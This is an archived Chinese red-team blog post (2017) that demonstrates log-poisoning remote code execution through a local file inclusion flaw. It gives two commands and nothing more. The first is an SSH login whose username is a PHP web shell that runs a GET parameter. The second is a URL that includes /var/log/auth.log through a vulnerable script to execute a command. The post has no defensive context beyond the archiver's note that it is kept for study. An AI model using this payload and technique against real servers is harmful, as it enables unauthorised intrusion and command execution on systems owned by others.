---
title: LFI SSH日志
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/LFI.html
published_at: '2017-02-20'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 登陆SSH：1ssh '<?php system($_GET[‘c’]); ?>'@192.168.1.105 包含文件：1http://192.168.1.105/lfi/lfi.php?file=/var/log/auth.log&c=ls
license: 版权归原作者所有
content_hash: sha256:9fc4a23f6676e9a458cdf3c4d562f6829911ee23804fa77f2838490e367a090b
---

> **原文标题**：LFI SSH日志
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/LFI.html>
> **发布日期**：2017-02-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

登陆SSH：

```nginx
ssh '<?php system($_GET[‘c’]); ?>'@192.168.1.105
```

包含文件：

```vim
http://192.168.1.105/lfi/lfi.php?file=/var/log/auth.log&c=ls
```
